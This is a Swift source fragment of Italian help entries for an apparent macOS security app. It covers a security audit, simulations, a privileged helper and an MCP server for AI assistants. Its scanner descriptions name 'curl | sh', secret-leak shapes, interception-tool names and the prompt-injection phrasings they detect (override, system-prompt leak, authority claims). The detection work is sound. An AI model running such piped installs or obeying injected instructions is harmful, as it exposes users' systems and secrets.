                • Protezione del trasporto (TLS): l’API di controllo viene raggiunta via TLS 1.3 e il certificato del Sensor è considerato attendibile solo tramite pinning della sua impronta (SHA-256 del certificato; nessuna verifica di CA o nome host). Durante l’associazione digiti a mano l’impronta mostrata sullo schermo del Sensor (non viene mai recuperata via rete). La richiesta di associazione è legata con una firma a quell’impronta e alla chiave di questo dispositivo, quindi un man-in-the-middle con un altro certificato fallisce. Se il Sensor rigenera il certificato (tls rotate), le connessioni vengono rifiutate; ripeti il pinning con «Registra / aggiorna impronta» usando il nuovo valore mostrato sul Sensor (mai automatico). Un Sensor associato prima del pinning continua a usare il testo in chiaro (con un avviso nella finestra); se il TLS fallisce non c’è alcun ripiego automatico sul testo in chiaro.
                """,
                recommendation: "Usa solo un codice di associazione effettivamente emesso dalla schermata operatore di un Sensor configurato da te. Se ti viene chiesto di inserire un codice sconosciuto, non associarti — verifica invece con chi amministra la rete."
            ),
            LocalizedEntry(
                id: "feat_security_health_checker",
                title: "Audit sicurezza Mac (punteggio e passaggi di correzione)",
                summary: "Verifica il Mac in aree come il rafforzamento del sistema, la difesa di rete, l'autenticazione e il controllo degli accessi, l'esposizione delle porte, la protezione da malware e la difesa fisica dei dispositivi, e mostra un punteggio da 0 a 100, un voto, e i passaggi per correggere ogni punto non superato. Disponibile nell'edizione gratuita.",
                details: """
                • Rafforzamento del sistema: 1. FileVault, 2. SIP (Protezione dell'integrità del sistema), 3. Gatekeeper, 4. aggiornamenti di sicurezza automatici, 5. Apple XProtect, 6. backup (l'ultimo backup di Time Machine ha al massimo 7 giorni; il ripristino non viene verificato).
                • Difesa di rete: 7. firewall di macOS, 8. modalità invisibile, 9. robustezza della cifratura Wi-Fi, 10. monitoraggio spoofing ARP, 11. blocco ARP del gateway, 12. rilevamento automatico del proxy (WPAD / PAC).
                • Autenticazione e controllo degli accessi: 13. configurazione dell'accesso SSH remoto (accesso root disattivato, solo autenticazione con chiave), 14. escalation dei privilegi sudo (verifica `NOPASSWD`), 15. file di credenziali degli agenti IA.
                • Servizi ed esposizione delle porte: 16. porte esposte.
                • Protezione da malware e download: 17. Protezione Web ed e-mail, 18. Protezione dalle minacce DNS, 19. protezione da phishing e link dannosi (avviso di sito fraudolento di Safari).
                • Porte fisiche e dispositivi: 20. Protezione fisica della porta da USB non autorizzato / BadUSB, 21. protezione connessione accessori macOS.
                • Non applicabile: firewall e modalità invisibile su una rete attendibile, SSH quando l'accesso remoto è disattivato, e la verifica sudo prima della connessione dell'helper sono esclusi dal punteggio.
                • 22. Certificati attendibili aggiunti (autorità di certificazione) (`trust_anchors`, difesa di rete): legge `security dump-trust-settings` per il dominio utente e il dominio amministratore. Un certificato ha lì impostazioni di attendibilità solo quando una persona, un amministratore o un profilo le ha impostate, quindi i certificati elencati sono quelli che qualcuno ha aggiunto. Le radici di Apple non vengono contate, e nemmeno un certificato il cui risultato di attendibilità è «deny» (sfiducia). Se il nome di un certificato aggiunto sembra uno strumento di intercettazione (mitm, proxy, charles, fiddler, burp, portswigger, zscaler, netskope, squid, inspection, sslsplit), la verifica non viene superata e lo nomina (al massimo 3 nomi). Qualsiasi altro certificato aggiunto (una radice aziendale, mkcert) viene mostrato come informazione e la verifica è superata (va bene se li hai configurati tu). Se il comando non può essere letto, la verifica risulta «non è stato possibile verificare». Perché: un proxy che legge il traffico cifrato, password e chiavi API comprese, ha bisogno che il Mac si fidi della sua autorità di certificazione. Cosa non vede: un certificato che un'applicazione porta con sé e quando è stato aggiunto un certificato; uno nuovo non viene notificato quando compare. Copertura del rilevamento: T1553.004 (parziale). Non modifica nulla e non invia nulla.
                • 23. Vulnerabilità probabilmente sfruttate (software installato) (`package_cve_exposure`, rafforzamento del sistema): controlla i pacchetti Homebrew e PHP. I pacchetti Homebrew letti con `brew list --versions` vengono confrontati con i dati firmati sulle CVE note (per Homebrew) distribuiti dall'aggiornatore e con l'elenco KEV della CISA che arriva ogni giorno. Non è superato se resta, in una versione interessata, una vulnerabilità confermata come sfruttata dalla CISA (KEV) o con EPSS pari o superiore al 90%, e indica nome del pacchetto e numero CVE (fino a 3 nella riga di stato). I riscontri coperti da un'accettazione del rischio non scaduta non contano. Per PHP legge la versione degli eseguibili in Homebrew, MAMP, Herd e PATH e le impostazioni di php.ini, FPM e Apache. PHP non supera la verifica con una versione precedente alla correzione (le due vulnerabilità critiche CVE-2026-109618 e CVE-2026-109619; corrette in 8.2.35, 8.3.36, 8.4.27 e 8.5.12; 8.1 e precedenti non hanno correzione) o con le condizioni di CVE-2026-115560 (un'impostazione php_binary o php_serialize, codice dell'applicazione che la cambia con ini_set() e upload_progress attivo, tutto insieme; ancora nessuna correzione). Le segnalazioni di gravità media o inferiore, come mod_php o upload_progress attivo, non la fanno fallire. Un php di Homebrew presente nei dati viene contato dai dati, non due volte. Gli eseguibili PHP vengono avviati solo per mostrare la versione. Nessuna connessione di rete. Il risultato viene conservato 30 minuti; se non termina in 20 secondi, la voce indica «Impossibile verificare». Senza pacchetti Homebrew e senza PHP la voce non è applicabile e non conta nel punteggio. Senza dati indica anch'essa «Impossibile verificare». Non si vedono il software diverso da PHP non installato con Homebrew, le vulnerabilità senza riga nei dati e le CVE entrate in KEV dopo l'ultimo elenco KEV (la riga di dettaglio mostra la versione dei dati e la data KEV). I file di sessione di PHP sono letti dalla scansione di rilevamento delle web shell, non da questa voce. La riga di stato indica quanti dei pacchetti installati sono presenti nei dati.
                • 24. Esposizione tramite Tailscale (`overlay_exposure`, difesa di rete): controlla che cosa la tailnet può vedere di questo Mac quando è in una tailnet. Con il blocco delle connessioni in ingresso di Tailscale (shields up) disattivato, il controllo fallisce se una porta a rischio (SSH, condivisione di file, controllo remoto, un database, un server di inferenza IA senza autenticazione e simili) è in ascolto dove la tailnet può raggiungerla. Contano solo gli ascolti legati a un carattere jolly o a un indirizzo della tailnet (100.64.0.0/10, fd7a:115c:a1e0::/48); un ascolto solo sull'indirizzo della LAN o sul loopback non conta. Fallisce anche se ngrok o cloudflared funziona accanto a Tailscale (giudicato dal nome del file eseguibile). L'annuncio come nodo di uscita o di route di sottorete e Tailscale SSH sono mostrati come stato e non fanno mai fallire il controllo. Legge `tailscale status --json` (solo se è in esecuzione), `tailscale debug prefs` (solo ShieldsUp, AdvertiseRoutes e RunSSH; il resto viene scartato e nessuna chiave viene registrata), l'elenco delle porte in ascolto e i nomi dei programmi in esecuzione. Non viene inviato nulla all'esterno e nessuna impostazione viene modificata. Se Tailscale non viene trovato o non è in esecuzione, la voce non si applica e non conta nel punteggio. Quando una porta a rischio è raggiungibile e il blocco in ingresso è disattivato, il controllo legge anche `tailscale debug netmap` (solo il PacketFilter, le regole ACL ricevute da questo dispositivo, e il numero dei peer, i dispositivi che questo Mac vede, che sono solo contati senza leggerne il contenuto; le chiavi di quell'output vengono scartate e nulla viene registrato). Una porta che quelle regole limitano a singoli dispositivi è mostrata come "N sorgenti" e non viene segnalata; una porta che nessuna regola consente non viene segnalata. Ma se il numero di origini raggiunge quasi tutti i dispositivi che questo Mac vede (almeno 5 dispositivi, 90 % o più), la porta è considerata senza restrizioni, viene segnalata e mostrata come «raggiungibile da quasi tutta la tailnet». Ciò non significa mai che la ACL sia corretta. Se le regole non si possono leggere con certezza (comando non consentito o fallito, output che non è il JSON atteso, regola con carattere jolly, intervallo o capability), il verdetto resta quello senza ACL e la porta viene ancora segnalata. Il firewall di macOS non è accettato come motivo per superare il controllo. Per bloccare le connessioni in ingresso, esegui `sudo tailscale set --shields-up` (le connessioni da questo Mac verso gli altri dispositivi continuano a funzionare).
                • 25. Esposizione SNMP (`snmp_exposure`, esposizione delle porte): legge la configurazione del servizio SNMP (snmpd) incluso in macOS. In /etc/snmp/snmpd.conf e nei file *.conf di snmpd.conf.d e snmpd.d, fallisce se una riga mantiene il nome di community SNMP predefinito senza limitare né l'origine né l'OID (rocommunity, rwcommunity, o un com2sec con origine default). Se snmpd è in ascolto (UDP 161 su un indirizzo diverso dal loopback), avvisa che altri dispositivi possono leggerne le informazioni ora; se è fermo, che potrebbero farlo appena attivato. La configurazione di fabbrica passa perché è limitata a un solo OID, e snmpd viene distribuito disattivato. Un servizio in ascolto con una configurazione sana (solo SNMPv3, per esempio) non è un errore. Vengono letti solo i file di configurazione e l'output di `netstat -an -p udp`; snmpd non viene avviato e nulla viene inviato in rete. I nomi di community non vengono mai mostrati né registrati. Le righe include di snmpd.conf non vengono seguite.
                • 26. Identificazione delle reti attendibili (collegamento registrato) (`trusted_network_identity`, difesa di rete): verifica se la rete registrata a cui il Mac è collegato è stata registrata insieme al tipo di collegamento (Open, WPA2 e così via). Una registrazione precedente senza questo dato è considerata attendibile solo dal MAC del gateway; una rete falsa con lo stesso MAC e una cifratura più debole passerebbe inosservata, quindi non è superata. Se il Mac non è su una rete registrata, non è applicabile e non rientra nel punteggio. Scegli «Registra di nuovo sulla rete attuale per salvare il collegamento» in «Reti registrate» nel menu per correggere (nome e livello di protezione non cambiano). Vengono letti solo l'elenco delle registrazioni sul dispositivo e il MAC del gateway già noto; nulla viene inviato in rete.
                • 27. Dati Alpine per la scansione delle immagini dei container (`container_image_map`, rafforzamento del sistema): verifica se sono installati i dati Alpine firmati con cui lo strumento MCP `run_container_image_scan` confronta un'immagine Alpine. L'app li installa una volta alla settimana. Finché non sono installati, un'immagine Alpine riceve «non controllato» (`no_map`), che non va letto come «non è stato trovato nulla». Non è applicabile, e resta fuori dal punteggio, se docker non è installato. Viene letto un solo file locale, non viene inviato nulla in rete e non viene eseguita alcuna scansione di immagini.
                • Voti: 100 = S, 85-99 = A, 70-84 = B, sotto 70 = C. Disponibile anche tramite lo strumento MCP `get_security_report`.
                • Punteggio e preimpostazioni: il punteggio è calcolato prendendo come ideale la preimpostazione «Sicurezza massima». Una protezione che le preimpostazioni attivano o disattivano conta come superata se è attiva e come non superata se è disattiva. Una protezione già controllata da una voce esistente non viene contata due volte. Le protezioni che richiedono Pro, o i cui prerequisiti non sono soddisfatti, non sono applicabili. La voce «Differenza dalla preimpostazione» (`preset_gap`) non rientra nel punteggio; elenca la differenza tra la preimpostazione scelta e «Sicurezza massima». Un punteggio più basso con una preimpostazione più leggera è il comportamento corretto.
                • Stato delle protezioni: una finestra che mostra, protezione per protezione (36), se ogni protezione attivata funziona davvero. Si apre dal menu («Audit sicurezza Mac» > 🛡️ Stato delle protezioni…) o con «Mostra tutte le protezioni…» sulla scheda all’inizio del rapporto di diagnostica (un riepilogo e solo le protezioni che non funzionano). Gli stati sono cinque: Attiva, Attiva in parte, Non attiva, Disattivato e Solo Pro. Una protezione che non funziona mostra il codice del motivo (per esempio `pro_not_active`, `helper_not_connected`, `system_extension_not_approved`) e una frase su causa e rimedio; a seconda del motivo c’è anche un pulsante: «Attiva Pro…», «Approva l’helper…» o «Apri Impostazioni di Sistema…». Si rilegge ogni 15 secondi e con «Controlla di nuovo». Una funzione Pro attiva solo per impostazione predefinita su un Mac senza Pro compare come «Solo Pro» e non conta come guasto. Finché una protezione non funziona, in alto nel menu c’è anche una riga «⚠️ Alcune protezioni non funzionano (N). Vedi perché…». Il giudizio usa gli stessi dati dei segni del menu, delle notifiche e dello strumento MCP `get_guard_status`. Quando l’aggiornamento dei dati di rilevamento si è fermato (`state_stale`), non c’è una notifica; compare solo nel menu e in questa finestra. Ogni riga indica che cosa controlla la protezione (il suo scopo) e dove si trova nel menu. Una riga che non funziona mostra anche la causa, l'effetto sul rilevamento, la situazione (quale ingresso si è fermato, numero e ora dei riavvii, nomi dei file non leggibili e motivo), passaggi numerati e i pulsanti disponibili (aprire le impostazioni di Accesso completo al disco, riavviare questa protezione, aprire questa funzione e così via). Anche il suggerimento del menu e la notifica iniziano con le stesse frasi (nome, scopo, ingresso, causa, effetto). I readers di `get_guard_status` contengono esempi di ciò che l'ultima scansione non ha potuto leggere (skippedSamples: percorso e motivo, al massimo 5).
                • Avviso di impostazione indebolita (attivo per impostazione predefinita): dopo una diagnosi, un'impostazione che alla volta precedente passava (o non si applicava) e ora fallisce viene segnalata con una sola notifica. Copre 10 impostazioni che non cambiano da sole (SSH, sudo, SIP, Gatekeeper, aggiornamenti automatici, XProtect, protezione anti-phishing del browser, protezione della connessione degli accessori, FileVault, aggiornamento del backup). Ciò che dipende dal momento (Wi-Fi, ARP, porte esposte) è escluso, così come le voci del firewall, il cui risultato dipende dalla rete connessa. Un controllo che non si è potuto misurare non conta. La prima diagnosi registra soltanto, lo stesso elemento non si ripete entro 24 ore, e un indebolimento avvenuto mentre l'avviso era disattivato non viene segnalato alla riattivazione. Non viene inviato nulla. Disattivalo con «Avvisa se un'impostazione si indebolisce» nel menu; il suo stato è configRegressionNotice in `get_guard_status`. L'edizione Linux ha la stessa funzione (la fa il demone dopo il suo audit orario, senza distinzione Pro).
                • Avvisi che la protezione si è fermata o indebolita (una protezione ferma, l'helper o l'estensione Endpoint Security fermi, lo stato della protezione illeggibile, un interruttore dei servizi di condivisione non riuscito, un nodo di uscita Tailscale offline o con il percorso non protetto): arrivano anche a Free, come a Pro (banner e cronologia degli avvisi). Lo stesso testo non si ripete entro 10 minuti e una finestra di manutenzione li tiene silenziosi, come per Pro. Gli avvisi di rilevamento non cambiano.
                • Verifica dei permessi delle estensioni del browser (voce di menu «🧩 Controlla i permessi delle estensioni del browser…»): legge il manifest.json delle estensioni dei browser della famiglia Chromium e le classifica in base alla combinazione dei permessi. debugger è alto; l'accesso a tutti i siti insieme a webRequest, cookies, tabs o scripting è medio; nativeMessaging, proxy, management e un permesso forte richiesto solo in seguito sono informativi. Un'estensione caricata in modalità sviluppatore, o aggiornata da un luogo diverso da uno store, riceve una nota invece di un livello. Rispetto allo stato che hai segnato come verificato, una nuova estensione o un permesso ampliato viene segnalato automaticamente (la notifica è Pro; solo una notifica, nulla viene fermato). Non si invia nulla in rete e l'elenco resta su questo Mac. Firefox non viene letto.
                """,
                recommendation: "Apri regolarmente il rapporto di audit, risolvi i punti contrassegnati con ⚠️ seguendo i passaggi di correzione, e mantieni almeno il voto A."
            ),
            LocalizedEntry(
                id: "feat_autonomous_sentinel",
                title: "Pattugliamento autonomo in background, aggiornamento delle definizioni ClamAV e scansioni pianificate",
                summary: "Ogni 4 ore, aggiorna in background l'audit di sicurezza, le porte, i dispositivi USB e lo stato di XProtect (tutte le edizioni). Pro avvisa inoltre in caso di calo del punteggio, aggiorna automaticamente le definizioni ClamAV, ed esegue una scansione antivirus giornaliera.",
                details: """
                • Audit periodico (tutte le edizioni): circa 30 secondi dopo l'avvio e poi ogni 4 ore, così i risultati restano aggiornati anche se rimani sulla stessa rete per ore.
                • Avviso di calo del punteggio (Pro): notifica quando il punteggio scende sotto 80 o falliscono 4 o più punti.
                • Definizioni ClamAV (Pro): esegue `freshclam` in silenzio.
                • Scansione pianificata (Pro): una volta al giorno, analizza `~/Downloads`, `~/Desktop` e `~/Library/LaunchAgents` con ClamAV. Le minacce vengono messe in quarantena automaticamente con un avviso urgente; un risultato pulito genera solo un discreto avviso di completamento. Se viene trovata solo la firma di test EICAR, non viene mostrato nulla, e viene registrata solo nella cronologia notifiche.
                """,
                recommendation: "In Pro, installa ClamAV affinché gli aggiornamenti delle definizioni e le scansioni pianificate vengano eseguiti automaticamente."
            ),
            LocalizedEntry(
                id: "feat_simulation_self_test",
                title: "Strumenti di simulazione (autotest)",
                summary: "Verifica in sicurezza che la difesa contro il ransomware, l'Air-Gap di rilevamento malware e il rilevamento dei rischi Docker funzionino, senza alcun attacco reale né danno ai file.",
                details: """
                • Posizione: in fondo a «Protezione malware (XProtect & ClamAV)».
                • 🚨 Simulazione difesa ransomware (Modalità test)…: esegue gli stessi passaggi di un tentativo di cifratura rilevato per verificare l'Air-Gap e la finestra di emergenza. Nessun file viene danneggiato.
                • 🚨 Simulazione Air-Gap collegata al rilevamento malware (test)…: esegue gli stessi passaggi di un vero rilevamento XProtect per verificare il contenimento e la finestra di emergenza. L'evento viene etichettato come simulazione.
                • ⚠️ Simulazione di rilevamento rischi Docker (Modalità test)…: verifica che arrivi la notifica di container privilegiato. Docker non viene toccato.
                • Nota: i test Air-Gap interrompono davvero temporaneamente la rete. Rilascia dalla finestra di emergenza (le simulazioni contano come alta affidabilità, quindi non si rilasciano da sole dopo 10 minuti; dopo fino a 1 ora passano alla modalità ridotta).
                • Per testare la protezione dei download puoi usare un file di test EICAR innocuo (nessun banner; viene registrato nella cronologia notifiche).
                """,
                recommendation: "Esegui una simulazione una volta dopo aver attivato Pro o modificato le impostazioni per confermare che notifiche e Air-Gap si comportino come previsto."
            ),
            LocalizedEntry(
                id: "feat_privileged_helper",
                title: "Strumento helper privilegiato (RoamSwitchHelper, XPC)",
                summary: "Solo le operazioni che richiedono i permessi root (firewall PF, servizi di condivisione, DNS, Air-Gap, ecc.) vengono eseguite da un helper LaunchDaemon con privilegi separati, tramite XPC.",
                details: """
                • Separazione dei privilegi: l'app principale viene eseguita con permessi utente normali e delega solo le modifiche alle regole pf, il controllo dei demoni di condivisione, le impostazioni DNS, il blocco ARP, l'hashing dei file critici e compiti simili a `RoamSwitchHelper`.
                • Registrazione: registrato tramite lo SMAppService di macOS come LaunchDaemon incluso nell'app. Il primo utilizzo richiede l'approvazione in Impostazioni di Sistema → Generali → Elementi login ed estensioni. Non può essere registrato se l'app non è nella cartella Applicazioni (faq_install_location).
                • Demoni collegati: vengono registrati anche i LaunchDaemon helper per la rete di sicurezza dell'Air-Gap (rilascio automatico dopo 10 minuti con bassa affidabilità, modalità ridotta dopo il limite con alta affidabilità) e la porta di avvio (fino a 90 secondi).
                • Verifica: le firme del codice (Team ID) vengono controllate alle connessioni XPC, rifiutando le chiamate da processi non autorizzati.
                • Nuova approvazione dopo un aggiornamento: l'app tenta automaticamente di passare al nuovo helper, ma macOS può comunque lasciarlo in attesa di approvazione. In tal caso l'icona nella barra dei menu passa a un avviso con «⚠️ È necessaria una nuova approvazione dopo l'aggiornamento», e viene inviata anche una notifica.
                • Salvataggio dei file di stato: i file di stato che l'helper e l'app salvano vengono scritti in un file temporaneo nella stessa cartella, scaricati su disco e poi rinominati al loro posto. Una destinazione che è un collegamento simbolico non viene scritta. Un file aggiornato da più processi, come l'app e il server MCP, viene bloccato prima di leggerlo e scriverlo. Un JSON in cui una chiave compare due volte è trattato come danneggiato, mai come un record vuoto.
                """,
                recommendation: "Approva l'helper quando richiesto al primo avvio. Se non è approvato, il menu mostra «⚠️ Approva il helper…». Se questo avviso o notifica compare dopo un aggiornamento, gli stessi passaggi (Impostazioni di Sistema > Generali > Elementi login ed estensioni) permettono di approvarlo di nuovo."
            ),
            LocalizedEntry(
                id: "feat_mcp_server",
                title: "Integrazione del server MCP (accesso per assistenti IA)",
                summary: "RoamSwitch.app include un server MCP (Model Context Protocol), così assistenti IA come Claude possono chiedere informazioni sullo stato di sicurezza del tuo Mac. Nessuno strumento modifica impostazioni, livelli di protezione, porte o dispositivi. Solo tre strumenti scrivono qualcosa, e solo nei propri file di registro.",
                details: """
                • Trasporto: solo stdio locale. Binario: `/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`.
                • Strumenti principali (43 in totale): `get_security_report` (audit di sicurezza), `verify_security_findings` (ricontrolla se i rilievi dell'audit sono ancora presenti; sola lettura; `change` distingue una correzione da un controllo che non si applicava), `get_exposed_ports`, `get_guard_status`, `audit_url_safety`, `audit_secrets`, `audit_mcp_configs` (controlla i file di configurazione dei client MCP alla ricerca di voci rischiose, compreso un server che legge testi scritti da altri accanto a uno che può eseguire comandi o inviare dati all'esterno (la configurazione di cui ha bisogno la prompt injection indiretta); locale, sola lettura; si apre anche in una finestra dedicata da Protezione malware → «🧩 Verifica la config. MCP (integrazioni IA)…»), `audit_agent_setup` (controlla i file di istruzioni, le skill e le impostazioni OpenClaw dati agli agenti IA alla ricerca di contenuti a rischio, come caratteri Unicode invisibili, istruzioni annullate, curl | sh e la forma di una fuga di segreti; con le stesse regole controlla anche la memoria degli agenti e, nei progetti registrati, `.vscode/tasks.json` (attività eseguite all'apertura della cartella) e `.github/workflows` (codice di pull request eseguito con i segreti, testo non attendibile inserito negli script, azioni di terzi non fissate a un commit); nelle impostazioni di Claude Code (`settings.json` e `settings.local.json` in `~/.claude` e nella cartella `.claude` di ogni progetto registrato) controlla anche una modalità di autorizzazione che esegue tutto senza chiedere, una regola di consenso che ammette qualsiasi comando, gli hook e un endpoint API modificato, e segnala le impostazioni diventate più permissive da quando lo stato è stato segnato come verificato (una regola di blocco rimossa, una regola di consenso ampia o un hook aggiunti, la modalità di autorizzazione alzata, il sandbox disattivato); il testo di regole e comandi non viene mai restituito; locale, sola lettura; si apre anche come finestra da Protezione malware → «🤖 Verifica i file di istruzioni degli agenti IA…»), `audit_security_logs`, `get_quarantine_status`, `get_notification_history`, `get_canary_status`, `get_port_anomaly_incidents`, `get_ssh_guard_incidents` (registri di forza bruta SSH e accessi SSH recenti; sola lettura), `get_runtime_threat_status`, `get_incident_timeline` (cronologia degli incidenti di contenimento),`run_container_image_scan`(confronta i pacchetti di un'immagine locale Alpine, Debian o Ubuntu, letta con docker save, con la mappa CVE della sua stessa distribuzione e versione; le altre distribuzioni e versioni sono indicate come non coperte; nell'immagine non viene eseguito nulla; sola lettura),`run_container_version_check`(verifica la versione upstream di ogni container in esecuzione, NGINX_VERSION per nginx, con gli avvisi pubblicati dal progetto; si legge solo l'output di docker e le altre variabili d'ambiente vengono scartate; sola lettura),`get_detection_coverage` (elenca le tecniche di attacco che RoamSwitch può e non può rilevare; sola lettura), `get_network_history` (apprendimento della cronologia di rete), `get_system_timeline` (registro giornaliero delle porte in ascolto, dei pacchetti Homebrew e degli hash dei principali file di configurazione, con ciò che è cambiato; sola lettura), `get_privilege_escalation_paths` (esegue il PathScope installato con i tuoi permessi e restituisce come un account potrebbe arrivare a root; sola lettura), `get_access_log_report` (esegue l'AccessScope installato con i tuoi permessi e restituisce gli attacchi trovati nei log web, SSH e di autenticazione leggibili; sola lettura), `get_link_guard_status` (modalità di Link Guard, dove viene applicata, elenchi di consentiti e di blocco aggiuntivo e blocchi degli ultimi 7 giorni; sola lettura), `get_vpn_status` (le impostazioni della VPN sulle reti non attendibili; lo stato reale del tunnel qui non si vede), `verify_fim` (ricalcola l'hash dei file di sistema critici leggibili e lo confronta con la baseline salvata; sola lettura), `run_package_cve_scan`, `run_package_cve_scan_languages`, `run_active_vuln_scan` (sonde non distruttive solo verso 127.0.0.1), `run_npm_audit_signatures` (contatta il registro npm; Pro, opt-in), e `get_app_help` (questa base di conoscenza).
                • Registro di esecuzione dei processi (Pro, sola lettura): `search_exec_events` (cerca gli eventi di avvio) e `get_process_tree` (antenati e discendenti di un processo).
                • Risorse: 4 documenti (`roamswitch://docs/features`, `roamswitch://docs/alerts-and-messages`, `roamswitch://docs/settings-guide`, `roamswitch://docs/troubleshooting`), 5 competenze (`roamswitch://skills/<nome>`: procedure passo per passo con cui un agente IA valuta gli avvisi di anomalia delle porte, i risultati della scansione attiva e delle CVE dei pacchetti, il ransomware e la cronologia degli incidenti, e chiude i riscontri) e 31 schede sulle minacce (`roamswitch://threat-briefs/<attore>`: riferimenti su attori statali, con le funzioni di RoamSwitch corrispondenti). In tutto 40 risorse.
                • Altri strumenti di sola lettura: `get_ransomware_entropy_guard_status` (avvisi di cifratura di massa basati sull'entropia, e i programmi e le cartelle esclusi da questa protezione), `get_browser_credential_watch_status` (letture degli archivi di password e cookie dei browser da parte di altri programmi, e le notifiche che hai fermato), `get_sensor_audit_results` (risultati di audit recuperati da un RoamSwitch Sensor associato; non richiede mai un audit), `get_vulnerability_scan_history` (quando ogni sonda della scansione attiva è stata eseguita l'ultima volta, su quale porta, e l'esito).
                • Controlli di rete di audit_url_safety: per impostazione predefinita `audit_url_safety` analizza solo su questo Mac e non invia nulla (`networkChecks` è `disabled`). Se attivi «Consenti anche agli strumenti di IA (MCP audit_url_safety) di controllare le destinazioni di reindirizzamento e il DNS dell'e-mail» nella finestra di controllo dei link (Protezione malware → «🔗 Controlla un link manualmente…»; disattivato per impostazione predefinita), per il link consegnato da un'IA fa ciò che fa quella finestra: richieste HEAD lungo i reindirizzamenti (al massimo 5 passaggi, 3 secondi per connettersi e 3 per trasferire, nessun corpo della pagina, nessun cookie né Referer, nessun proxy), la data di inizio del certificato TLS e interrogazioni MX, SPF e DMARC per un indirizzo e-mail. Non si connette mai a indirizzi di loopback, privati, link-local, CGNAT, unique-local o di metadati cloud (un reindirizzamento verso uno di essi interrompe il tracciamento e `redirectBlockedReason` ne indica il motivo) e consente 10 controlli al minuto, URL fino a 2048 caratteri e 30 secondi a chiamata. Poiché l'indirizzo lo sceglie l'IA, l'URL stesso può raggiungere l'host che nomina: attivalo solo se lo accetti.
                • Processi in pausa ed elenchi fermati: `get_canary_status` elenca anche i processi che l'helper tiene in pausa dopo un rilevamento (`pausedProcesses`: pid, nome, percorso, quando è stato messo in pausa, perché e come rilasciarlo). Quell'elenco è leggibile solo da root, quindi risponde l'app RoamSwitch in esecuzione (Pro); se non risponde, `available` è false e un elenco vuoto non significa che nulla sia in pausa. `get_guard_status` (la voce `ransomwareEntropyGuard`) e `get_ransomware_entropy_guard_status` mostrano i programmi e le cartelle esclusi dalla protezione anti-ransomware (`userExcludedFolders`), e `get_guard_status` le notifiche fermate per il traffico periodico e per l'accesso alle credenziali del browser (`userExclusions`). Tutto è di sola lettura: si modifica nell'app con la password di amministratore, mai tramite MCP. Un elenco che non si è potuto leggere lo dice (`unreadable`, `userExclusionsUnreadable`, `userExcludedFoldersUnreadable` true), il che non equivale a un elenco vuoto.
                • Registro delle chiamate: ogni `tools/call` viene registrata in `~/Library/Application Support/RoamSwitch/mcp_tool_call_log.jsonl` (modalità 0600, le ultime 2000 chiamate): ora, nome dello strumento, nomi degli argomenti (mai i valori), come è finita la chiamata e quanto è durata. Una chiamata mai conclusa resta `started`. Nulla viene inviato altrove.
                • Lingua: le risposte seguono l'impostazione della lingua dell'app. `get_app_help` accetta un argomento `language` (ja / en / zh-Hans / zh-Hant / ko / de / fr / es / it / pt-PT).
                • Strumenti che scrivono stato locale: `run_active_vuln_scan` (aggiunge i risultati alla cronologia locale delle scansioni), `audit_security_logs` (aggiorna il riferimento dei modelli di log e la cronologia notifiche, tranne mentre il controllo periodico dei log è in funzione) e `run_npm_audit_signatures` (npm scrive la propria cache e i propri log) scrivono stato locale, quindi il loro suggerimento MCP di sola lettura è falso. Nessuno modifica un'impostazione o il livello di protezione.
                • audit_mcp_configs: Segnala inoltre, nell'env di un server MCP, le variabili che fanno passare il suo traffico da un proxy (HTTP_PROXY, HTTPS_PROXY, ALL_PROXY), gli fanno considerare attendibile un'autorità di certificazione aggiuntiva (NODE_EXTRA_CA_CERTS, SSL_CERT_FILE, SSL_CERT_DIR, REQUESTS_CA_BUNDLE, CURL_CA_BUNDLE, GIT_SSL_CAINFO) o disattivano il controllo dei certificati (NODE_TLS_REJECT_UNAUTHORIZED=0) (traffic_interception_env, gravità medium). I valori non vengono mai mostrati e di un proxy si mostra solo l'host. Può trattarsi di una corretta impostazione di un proxy aziendale; il messaggio lo dice.
                • Sicurezza: nessuno strumento modifica un'impostazione o il livello di protezione, quindi nemmeno un'IA manipolata tramite prompt injection può cambiare il livello di protezione o isolare le porte.
                • Il rilevamento di formulazioni a forma di istruzione copre ora anche le richieste di elencare gli strumenti o di rivelare chiavi API, token o variabili d'ambiente (system-prompt-leak), le richieste di confermare o rispondere di avere l'autorità (authority-claim) e gli ordini di riferire che qualcosa è sicuro, che non ci sono minacce o che è risolto (instruction-override). Il numero di categorie non cambia.
                • Rilevamento delle modifiche alla configurazione degli agenti IA: una notifica in background che confronta con lo stato accettato premendo «Segna questo stato come verificato». È solo Pro e non gira finché non c'è uno stato accettato. Il suo stato compare nella finestra di verifica e come agentSetupWatch in `get_guard_status` (motivo no_baseline o pro_not_active); finché non c'è uno stato accettato, la finestra di verifica dice che parte premendo il pulsante. Una notifica nomina i file e ciò che è cambiato (aggiunto, definizione di server MCP modificata, impostazione più permissiva), e la stessa modifica non si ripete. Disattivala con «Avvisa automaticamente delle modifiche alla configurazione degli agenti IA (Pro)» nel menu (attiva per impostazione predefinita). Lo stato accettato è nell'account di questo Mac, quindi un agente che gira come lo stesso utente può modificarlo. Non viene inviato nulla. L'edizione Linux ha la stessa funzione (la fa il demone, senza distinzione Pro).
                • Nuovi rilievi di audit_mcp_configs: un server https su un altro host la cui configurazione non contiene credenziali (remote_no_auth, medium; nessun problema se il client accede con OAuth alla connessione) e un server avviato per restare in ascolto su tutte le interfacce (`--host 0.0.0.0` e simili; mcp_wide_bind, high).
                • SARIF: `audit_mcp_configs`, `audit_agent_setup`, `run_active_vuln_scan`, `run_package_cve_scan`, `run_package_cve_scan_languages` restituiscono anche SARIF 2.1.0 con `format: "sarif"`.
                • get_system_timeline: restituisce le istantanee giornaliere che l'app conserva (fino a 90 giorni) dei socket in ascolto, dei pacchetti Homebrew e degli hash dei principali file di configurazione, e le modifiche tra di esse. `since` accetta `yyyy-MM-dd` o `7d`. Il contenuto dei file non viene mai salvato né restituito. Corrisponde a `roamswitch timeline --since` dell'edizione Linux.
